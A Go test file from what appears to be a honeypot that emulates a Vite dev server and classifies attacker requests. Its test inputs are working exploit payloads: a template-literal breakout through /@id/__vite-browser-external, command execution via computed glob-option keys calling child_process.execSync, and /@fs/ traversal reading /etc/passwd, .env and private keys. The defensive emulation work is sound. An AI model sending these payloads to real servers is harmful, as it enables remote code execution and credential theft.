package vite

import (
	"fmt"
	"slices"
	"strings"
	"testing"

	"labrea/internal/shell"
)

// breakout is the attacker's request of 2026-12-21: the stub's template literal and Proxy are
// closed, code follows, and a new Proxy takes the rest of the stub.
func breakout(code string) string {
	var b strings.Builder
	for _, c := range []byte("`);}});\n" + code + ";\nvar z=new Proxy({},{get(_,key){throw new Error(`") {
		if c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || strings.IndexByte("/:;,=._-()!*$+@", c) >= 0 { // decodeURI keeps reserved characters encoded
			b.WriteByte(c)
		} else {
			fmt.Fprintf(&b, "%%%02X", c)
		}
	}
	return "/@id/__vite-browser-external:" + b.String() + "?import"
}

// get sends one GET to the emulation on h and keeps the server's state.
func get(h *labHost, st *State, target string) Response {
	r := Serve(h, Request{Method: "GET", URL: target, Config: Config{Root: h.root}, State: *st})
	*st = r.State
	return r
}

func message(r Response) string {
	_, m, _ := strings.Cut(r.Error, `"message":"`)
	m, _, _ = strings.Cut(m, `","stack"`)
	return m
}

// A computed key in glob options is evaluated: Vite names the key it does not know.
func TestGlobComputedKey(t *testing.T) {
	h := newLab(t)
	var st State
	r := get(h, &st, breakout("import.meta.glob('./*',{[Function`return 'NxV124815'```]:1})"))
	if r.Status != 500 || message(r) != `Unknown glob option \"NxV124815\"` || r.Class != "exploit" {
		t.Errorf("marker: %d %q %s", r.Status, message(r), r.Class)
	}
	if !strings.Contains(r.Error, "parseGlobOptions (file:///home/azureuser/merchant-dashboard/node_modules/vite/dist/node/chunks/config.js:28302:37)") {
		t.Errorf("marker stack: %s", r.Error)
	}

	r = get(h, &st, `/@id/__vite-browser-external:y$%7Bimport.meta.glob(%22/src/*.jsx%22,%7B%5BFunction%60return%20process.getBuiltinModule(%22child_process%22).execSync(%22id%22).toString().trim()%60%60%60%5D:1%7D)%7D/z`)
	if r.Status != 500 || message(r) != `Unknown glob option \"uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\"` {
		t.Errorf("command: %d %q", r.Status, message(r))
	}
	// the stub holds the suffix twice: Vite evaluates both globs' options
	want := []Call{{Sink: "glob", API: "child_process.execSync", Arg: "id"}, {Sink: "glob", API: "child_process.execSync", Arg: "id"}}
	if r.Class != "command" || !slices.Equal(r.Calls, want) {
		t.Errorf("command: class %s, calls %+v", r.Class, r.Calls)
	}

	// ToPropertyKey calls an object's own toString: the command in it runs
	r = get(h, &st, breakout("import.meta.glob('./*',{[{toString:Function`return process.getBuiltinModule('child_process').execSync('id').toString()`}]:1})"))
	if r.Status != 500 || message(r) != `Unknown glob option \"uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\n\"` ||
		r.Class != "command" || !slices.Equal(r.Calls, want) {
		t.Errorf("toString key: %d %q %s %+v", r.Status, message(r), r.Class, r.Calls)
	}

	// computed member access inside the key is still an obfuscation: not run
	r = get(h, &st, breakout("import.meta.glob('./*',{[Function`return process[\"getBuiltin\"+\"Module\"](\"child_process\").execSync(\"id\")```]:1})"))
	if r.Status != 500 || message(r) != "Vite is unable to parse the glob options as the value is not static" || len(r.Calls) != 0 {
		t.Errorf("obfuscated: %d %q %+v", r.Status, message(r), r.Calls)
	}

	// a Function not called: the key is its source, as V8 prints it
	r = get(h, &st, breakout("import.meta.glob('./*',{[Function`return 'NxV124815'`]:1})"))
	if r.Status != 500 || message(r) != `Unknown glob option \"function anonymous(\n) {\nreturn 'NxV124815'\n}\"` {
		t.Errorf("uncalled marker: %d %q", r.Status, message(r))
	}

	// a method in glob options: findCorrespondingCloseParenthesisPosition ends the call at the
	// method's "()", so rollup fails to parse it and the options never run
	r = get(h, &st, breakout("import.meta.glob('./*',{[Function`return process.getBuiltinModule('child_process').execSync('id').toString()```]() {}})"))
	if r.Status != 500 || message(r) != "Expected ',', got '<eof>'" || len(r.Calls) != 0 {
		t.Errorf("method key: %d %q %+v", r.Status, message(r), r.Calls)
	}

	// an Object.prototype name is "in" Vite's knownOptions: its type check throws a TypeError, with no pos
	r = get(h, &st, breakout("import.meta.glob('./*',{['toString']:1})"))
	if r.Status != 500 || message(r) != "allowedTypes.includes is not a function" || strings.Contains(r.Error, `"loc"`) ||
		!strings.Contains(r.Error, `"frame":""`) || strings.Contains(r.Error, "28289:18") ||
		!strings.Contains(r.Error, "parseGlobOptions (file:///home/azureuser/merchant-dashboard/node_modules/vite/dist/node/chunks/config.js:28305:21)") {
		t.Errorf("toString key: %d %s", r.Status, r.Error)
	}
}

func TestEvalComputedKeys(t *testing.T) {
	h := newLab(t)
	for src, want := range map[string][]string{
		"{[1]: 1}":                            {"1"},
		"{[1.5]: 1, [1e21]: 1, [-0]: 1}":      {"0", "1.5", "1e+21"},
		"{[true]: 1, [null]: 1, [void 0]: 1}": {"true", "null", "undefined"},
		"{[[1, [2, 3]]]: 1, [{}]: 1}":         {"1,2,3", "[object Object]"},
		"{['a' + 'b']: 1, [`c${1}`]: 2}":      {"ab", "c1"},
		"{[process]: 1}":                      {"undefined"}, // evalValue's process is undefined
		// for...in order: array indexes ascending, then the rest as added
		"{b: 1, [2]: 1, a: 1, 1: 1, ['01']: 1, [4294967295]: 1, [4294967294]: 1}": {"1", "2", "4294967294", "b", "a", "01", "4294967295"},
		"{a: 1, [0]: 1, ...{[3]: 1, c: 1}, b: 1, ['a']: 2}":                       {"0", "3", "a", "c", "b"},
		// ToPropertyKey of functions, host objects and regular expressions, as Node prints them
		"{[Function`return 'k'`]: 1}":       {"function anonymous(\n) {\nreturn 'k'\n}"},
		"{[Function`return process```]: 1}": {"[object process]"},
		"{[globalThis]: 1, [JSON]: 1}":      {"[object global]", "[object JSON]"},
		"{[Object]: 1, [/a/g]: 1}":          {"function Object() { [native code] }", "/a/g"},
		// methods are functions; a __proto__: object is the prototype, its keys come last
		"{[1]() {}, a(x) { return {x} }}":                   {"1", "a"},
		"{a: 1, __proto__: {a: 2, b: 3}, ['__proto__']: 4}": {"a", "__proto__", "b"},
		"{__proto__: 1, 'x': 2}":                            {"x"},
		"{a: 1, __proto__: ['x', 'y']}":                     {"a", "0", "1"},
		// ToPrimitive: an object's own or inherited toString and valueOf run
		"{[{toString: Function`return 'NxV'`}]: 1}":                            {"NxV"},
		"{[{__proto__: {toString: Function`return 'p'`}}]: 1}":                 {"p"},
		"{[{toString: 1, valueOf: Function`return 'v'`}]: 1}":                  {"v"},
		"{[{valueOf: Function`return 'v'`}]: 1}":                               {"[object Object]"},
		"{[[{toString: Function`return 'a'`}, 2]]: 1}":                         {"a,2"},
		"{[`${{toString: Function`return 't'`}}`]: 1}":                         {"t"},
		"{[{valueOf: Function`return 1`} + 1]: 1}":                             {"2"},
		"{[{toString: Function`return 'x'`} + 'y']: 1}":                        {"xy"},
		"{[[{toString: Function`return 'j'`}].join('-')]: 1}":                  {"j"},
		"{[Object.fromEntries([[{toString: Function`return 'f'`}, 1]]).f]: 1}": {"1"},
		// numeric literal keys are Number#toString of their value
		"{0x10: 1, 0b11: 1, 0o17: 1, 017: 1, 08: 1, [0b11 + 0o17]: 1, 1_000: 1, 1e400: 1}": {"3", "8", "15", "16", "18", "1000", "Infinity"},
	} {
		ev := &evaluator{h: h, sink: "glob"}
		v, err := ev.evalOptions(src)
		if err != nil || v.k != vObj {
			t.Errorf("%s: %+v %v", src, v, err)
			continue
		}
		if keys, _ := enumerate(v); !slices.Equal(keys, want) {
			t.Errorf("%s: keys %q, want %q", src, keys, want)
		}
	}
	for _, src := range []string{
		"{[Function`return process[\"env\"]```]: 1}", // computed member
		"{[Function`return String.fromCharCode(105, 100)```]: 1}",
		"{[a]: 1}", // a ReferenceError in evalValue's scope
		"{[1]}", "{[1] 1}", "{a() {}", "{a() {} b: 1}",
		"{get a() { return 1 }}",                 // accessors are not followed
		"{[{toString() { return 'x' }}]: 1}",     // a method's body is not run
		"{[{toString: 1}]: 1}",                   // TypeError: Cannot convert object to primitive value
		"{[{toString: Function`return {}`}]: 1}", // the same
		"{[{toString: Function`return a`}]: 1}",  // a ReferenceError in toString
		"{0b2: 1}", "{[0x]: 1}",
	} {
		ev := &evaluator{h: h, sink: "glob"}
		if v, err := ev.evalOptions(src); err == nil {
			t.Errorf("%s: %+v, want an error", src, v)
		}
	}
	c := &run{h: h, root: h.root, st: &State{}}
	for src, want := range map[string]string{"{[1]: 1}": `Unknown glob option "1"`, "{[false]: 1}": `Unknown glob option "false"`,
		"{['eager']: 1}": `Expected glob option "eager" to be of type boolean, but got number`, "{[1]() {}}": `Unknown glob option "1"`,
		"{query() {}}":          `Expected glob option "query" to be of type object or string, but got function`,
		"{__proto__: {NxV: 1}}": `Unknown glob option "NxV"`, "{__proto__: ['x']}": `Unknown glob option "0"`,
		"{0x10: 1}": `Unknown glob option "16"`, "{[{toString: Function`return 'NxTS'`}]: 1}": `Unknown glob option "NxTS"`} {
		if _, e := c.globOptions(src, 0, 0); e == nil || e.Message != want || e.noPos {
			t.Errorf("%s: %+v, want %s", src, e, want)
		}
	}
	for _, src := range []string{"{['toString']: 1}", "{['__proto__']: 1}", "{['constructor']: 'x'}", "{hasOwnProperty: 1}"} {
		if _, e := c.globOptions(src, 0, 0); e == nil || e.Message != "allowedTypes.includes is not a function" || !e.noPos {
			t.Errorf("%s: %+v, want the TypeError", src, e)
		}
	}
	if _, e := c.globOptions("{__proto__: 1}", 0, 0); e != nil {
		t.Errorf("{__proto__: 1}: %+v", e)
	}
	if o, e := c.globOptions("{['eager']: true, [`im` + 'port']: 'default'}", 0, 0); e != nil || !o.eager || o.imp != "default" {
		t.Errorf("known computed keys: %+v %v", o, e)
	}
	// the query's inherited keys are type-checked (for...in) but not in the query (Object.keys)
	if o, e := c.globOptions("{query: {__proto__: {a: 1}, b: 2}}", 0, 0); e != nil || o.query != "?b=2" {
		t.Errorf("query prototype: %+v %v", o, e)
	}
	if _, e := c.globOptions("{query: {__proto__: {a: {}}}}", 0, 0); e == nil || e.Message != `Expected glob option "query.a" to be of type string, number, or boolean, but got object` {
		t.Errorf("query prototype type: %+v", e)
	}
}

// An import of /@fs/<path> resolves with no existence check and widens the allow list.
func TestImportFsPrefix(t *testing.T) {
	h := newLab(t)
	h.files["/etc/app.conf"] = labFile{"a=1\n", 1797565435339, true}
	h.files["/etc/ssl/server.pem"] = labFile{"-----BEGIN PRIVATE KEY-----\n", 1797565435339, true}
	h.dirs["/etc/ssl"] = true
	var st State
	for _, c := range []struct{ spec, url, allowed string }{
		{"/@fs/etc/passwd", "/@fs/etc/passwd", "/etc/passwd"}, // no extension: a JS request, the specifier stays
		{"/@fs/etc/app.conf", "/@fs/etc/app.conf?import", "/etc/app.conf"},
		{"/@fs/home/azureuser/merchant-dashboard/src/api.js", "/src/api.js", ""},
		{"/@fs/etc/missing.txt", "/etc/missing.txt?import", "/etc/missing.txt"}, // missing: the path is the URL
		{"/@fs/etc/missing", "/etc/missing", "/etc/missing"},
		{"/@fs/C:/Windows/win.ini", "/@id/C:/Windows/win.ini?import", "C:/Windows/win.ini"},
		{"/@fs/home/azureuser/merchant-dashboard/.env", "/.env", ""},
		{"/@fs/etc/ssl/server.pem", "/@fs/etc/ssl/server.pem?import", "/etc/ssl/server.pem"},
		{"/@fs/etc/hostname/", "/etc/hostname/?import", "/etc/hostname/"}, // existsSync: ENOTDIR
		{"/@fs/etc/", "/@fs/etc/?import", "/etc/"},
	} {
		r := get(h, &st, breakout("import '"+c.spec+"'"))
		want := "import '" + c.spec + "'"
		if c.url != c.spec {
			want = `import "` + c.url + `"`
		}
		if r.Status != 200 || strings.Count(r.Body, want) != 2 {
			t.Errorf("%s: %d, want %s in\n%s%s", c.spec, r.Status, want, r.Body, r.Error)
		}
		if c.allowed != "" && !slices.Contains(r.Allowed, c.allowed) {
			t.Errorf("%s: allowed %q, want %s", c.spec, r.Allowed, c.allowed)
		}
	}
	if r := get(h, &st, breakout("import('/@fs/etc/app.conf')")); r.Status != 200 || strings.Count(r.Body, `import("/@fs/etc/app.conf?import")`) != 2 {
		t.Errorf("dynamic import: %d\n%s%s", r.Status, r.Body, r.Error)
	}
	for range 2 { // the second from the transform cache
		if r := get(h, &st, "/@fs/etc/passwd"); r.Status != 200 || !strings.Contains(r.Body, "root:x:0:0:root:/root:/bin/bash") || r.Class != "exploit" {
			t.Errorf("/@fs/etc/passwd: %d %s %.200s", r.Status, r.Class, r.Body)
		}
	}
	if r := get(h, &st, "/src/api.js"); r.Class != "probe" {
		t.Errorf("/src/api.js: class %s", r.Class)
	}
	// the query is normalized with the path: its dot segments move it
	c := &run{h: h, root: h.root, st: &State{}}
	if u, resolved, _, _, ok := c.normalizeURL("/@fs/etc/passwd?x=/../../etc/app.conf", h.root+"/src/App.jsx"); !ok || u != "/@fs/etc/app.conf?import" || resolved != "/etc/app.conf" {
		t.Errorf("query dot segments: %q %q %v", u, resolved, ok)
	}
	// fs.deny holds when the file is served
	for _, u := range []string{"/.env", "/@fs/home/azureuser/merchant-dashboard/.env", "/@fs/etc/ssl/server.pem"} {
		if r := get(h, &st, u); r.Status != 403 || strings.Contains(r.Body, "PAYMENTS_API") || strings.Contains(r.Body, "PRIVATE KEY") {
			t.Errorf("%s: %d %.200s", u, r.Status, r.Body)
		}
	}

	// cleanUrl's /[?#].*$/ cannot cross a line break: the whole id is the URL and goes in the allow list
	st = State{}
	if r := get(h, &st, breakout(`import '/@fs/etc/passwd\x3fa\nb'`)); r.Status != 200 || strings.Count(r.Body, `import "/etc/passwd?a\nb"`) != 2 ||
		!slices.Equal(r.Allowed, []string{"/etc/passwd?a\nb"}) {
		t.Errorf("line break in the query: %d %q\n%s%s", r.Status, r.Allowed, r.Body, r.Error)
	}
	// readFile refuses a path with a NUL before it opens anything: in the root, or allowed by an import
	if r := get(h, &st, breakout(`import '/@fs/etc/passwd\0'`)); r.Status != 200 || !slices.Contains(r.Allowed, "/etc/passwd\x00") {
		t.Errorf("NUL import: %d %q %s", r.Status, r.Allowed, r.Error)
	}
	for _, p := range []string{"/home/azureuser/merchant-dashboard/.env", "/etc/passwd"} {
		want := `The argument 'path' must be a string, Uint8Array, or URL without null bytes. Received '` + p + `\\x00'`
		if r := get(h, &st, "/@fs"+p+"%00"); r.Status != 500 || message(r) != want || !strings.Contains(r.Error, "open (node:internal/fs/promises:636:10)") {
			t.Errorf("%s: %d %q", p, r.Status, message(r))
		}
	}
}

func TestInspectStr(t *testing.T) {
	for s, want := range map[string]string{"/a\x00": `'/a\x00'`, "a'b": `"a'b"`, `a'"b`: "`a'\"b`", "a'\"`b": `'a\'"` + "`b'",
		"a\\b\n\t\x7f\u0085é": `'a\\b\n\t\x7F\x85é'`} {
		if got := inspectStr(s); got != want {
			t.Errorf("%q: %s, want %s", s, got, want)
		}
	}
}

// normalizeResolvedIdToUrl's fs.existsSync runs as the dev user: a file in a directory it cannot
// search does not exist, so its import is not rewritten to /@fs/.
func TestExistsAsDevUser(t *testing.T) {
	root := "/home/azureuser/merchant-dashboard"
	sh := &shellHost{h: &shell.Host{User: "azureuser", Cwd: root, Meta: map[string]string{"/root": "0700 root root"},
		Files: map[string]string{"/root/.bashrc": "x\n", "/etc/hostname": "vm\n", root + "/index.html": "<p>\n"}}}
	for p, want := range map[string]bool{"/root/.bashrc": false, "/root/.ssh/id_rsa": false, "/root": true, "/etc/hostname": true,
		"/etc/hostname/": false, "/etc/": true, "/etc/missing": false} {
		if got := exists(sh, p); got != want {
			t.Errorf("exists(%s) = %v", p, got)
		}
	}
	c := &run{h: sh, root: root, st: &State{}}
	for spec, want := range map[string]string{"/@fs/root/.bashrc": "/root/.bashrc", "/@fs/etc/hostname": "/@fs/etc/hostname"} {
		if u, _, _, _, ok := c.normalizeURL(spec, root+"/index.html"); !ok || u != want {
			t.Errorf("%s: %q %v, want %s", spec, u, ok, want)
		}
	}
	// tryStatSync answers EACCES as a miss: the import does not resolve
	if u, _, _, _, ok := c.normalizeURL("/root/.bashrc", root+"/index.html"); ok {
		t.Errorf("/root/.bashrc: %q resolved", u)
	}
	ev := &evaluator{h: sh, sink: "glob"}
	if v, err := ev.evalOptions("{query: Function`return process.getBuiltinModule('fs').existsSync('/root/.bashrc')```}"); err != nil || v.o.m["query"].k != vBool || v.o.m["query"].b {
		t.Errorf("fs.existsSync: %+v %v", v, err)
	}
}

// /@fs/ imports add any path: the allow list stays bounded in bytes.
func TestAllowBounded(t *testing.T) {
	c := &run{st: &State{}}
	c.allow("/" + strings.Repeat("a", 4096))
	for i := range 100 {
		c.allow(fmt.Sprintf("/%d/%s", i, strings.Repeat("b", 4000)))
	}
	n := 0
	for _, a := range c.st.Allow {
		n += len(a)
	}
	if n > maxAllowBytes || len(c.st.Allow) < 60 || strings.HasPrefix(c.st.Allow[0], "/a") {
		t.Errorf("%d entries, %d bytes", len(c.st.Allow), n)
	}
}

func TestFsPathFromID(t *testing.T) {
	for id, want := range map[string]string{"/@fs/etc/passwd": "/etc/passwd", "/@fs//etc/../etc/hostname": "/etc/hostname",
		"/@fs/../../etc/passwd": "/etc/passwd", "/@fs/": "/", "/@fs/etc/": "/etc/", "/@fs/C:/Windows/../win.ini": "C:/win.ini",
		"/@fs/c:/x": "c:/x", "/@fs/C:": "C:", "/@fs/etc/passwd?x=/../../home/a/.ssh/config": "/home/a/.ssh/config",
		"/@fs/etc/passwd?import": "/etc/passwd?import"} {
		if got := fsPathFromID(id); got != want {
			t.Errorf("%s: %s, want %s", id, got, want)
		}
	}
}
